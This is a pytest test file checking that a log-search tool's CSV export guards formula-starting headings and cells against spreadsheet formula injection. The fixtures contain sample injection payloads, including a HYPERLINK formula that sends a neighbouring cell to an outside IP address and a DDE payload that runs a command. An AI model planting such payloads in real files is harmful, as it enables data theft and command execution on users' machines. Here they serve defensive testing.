"""`POST /v1/query/export` as CSV: the heading row is guarded as every other row is.

The headings of an event export are the field names found in the events, and a field
name is whatever the sender of an event wrote as a JSON key: ingest renames only keys
that start with `_` (`trailgrep.core.rename_reserved`). A name that starts a formula was
written to the first row as it came, so a spreadsheet ran what a sender of events wrote.
"""

import csv
import io

import pytest
from queryapi_testlib import NOW, Clock, body_text, stamp

from trailgrep.api import Router
from trailgrep.api.testing import FakeApp, call
from trailgrep.core import rename_reserved

LINK = '=HYPERLINK("http://198.51.100.9/?"&B2,"Open the full event")'
DDE = "+cmd|' /C calc'!A0"
AT = "@SUM(1+1)"
MINUS = "-2+3"
TAB = "\t=1+1"
NUMBER = "-5"


@pytest.fixture
def export():
    from trailgrep.api.routes import indexes, query, saved
    app = FakeApp(now=Clock())
    router = Router()
    for module in (query, indexes, saved):
        module.register(router)
    sent = {"_time": stamp(NOW - 5), "_type": "test:odd", "note": LINK, LINK: "x", DDE: "y",
            AT: "z", MINUS: "m", TAB: "t", NUMBER: "n", "plain": "v"}
    named = {LINK: "x", DDE: "y", AT: "z", MINUS: "m", TAB: "t"}
    assert rename_reserved(dict(named)) == named        # ingest keeps these names as sent
    app.engine.add("odd", [sent])

    def run(query_text="_index=odd", **options):
        answer = call(app, router, "POST", "/v1/query/export",
                      dict({"query": query_text}, **options))
        assert answer.status == 200, body_text(answer)
        return list(csv.reader(io.StringIO(body_text(answer), newline="")))

    yield run
    service = app.services.get("queryapi")
    if service is not None:
        service.stop()


def live(cells):
    return [cell for cell in cells if cell[:1] in "=+-@\t\r" and cell != NUMBER]


def test_a_cell_that_starts_a_formula_is_guarded(export):
    heading, row = export()
    assert dict(zip(heading, row))["note"] == "'" + LINK


def test_a_heading_that_starts_a_formula_is_guarded_like_a_cell(export):
    """The field name of one event is not a live cell of the first row (a link that
    sends the neighbouring cell to another host, or a DDE command)."""
    heading, row = export()
    assert not live(heading), heading
    for name in (LINK, DDE, AT, MINUS, TAB):
        assert "'" + name in heading
    # The values stay under their own headings, and a number is left as it is.
    found = dict(zip(heading, row))
    assert (found["'" + LINK], found["'" + DDE], found["'" + AT]) == ("x", "y", "z")
    assert found[NUMBER] == "n" and found["plain"] == "v"
    assert heading[:2] == ["_time", "_index"]


def test_the_fields_a_caller_chose_are_guarded_too(export):
    heading, row = export(fields=[AT, "plain", LINK])
    assert heading == ["'" + AT, "plain", "'" + LINK] and row == ["z", "v", "x"]


def test_raw_cells_writes_headings_and_cells_as_they_are(export):
    """A program reads the file, not a spreadsheet: nothing is changed."""
    heading, row = export(raw_cells=True)
    assert set((LINK, DDE, AT, MINUS, TAB)) <= set(heading)
    assert dict(zip(heading, row))["note"] == LINK
    heading, row = export(fields=[AT, "note"], raw_cells=True)
    assert heading == [AT, "note"] and row == ["z", LINK]


def test_the_heading_of_a_table_is_guarded(export):
    """A column of a table is named by the query, and a value of a `by` field is a
    cell: both are guarded, and plain names are written as they are."""
    heading, row = export("_index=odd | stats count() as events by note")
    assert heading == ["note", "events"] and row == ["'" + LINK, "1"]
    from trailgrep.queryapi import export as module
    assert module._heading(["plain", AT, LINK, NUMBER], True) == \
        ["plain", "'" + AT, "'" + LINK, NUMBER]
    assert module._heading([AT, LINK], False) == [AT, LINK]


def test_an_export_with_no_events_has_a_plain_heading(export):
    assert export("_index=odd nothing=here", fields=["plain", AT]) == [["plain", "'" + AT]]
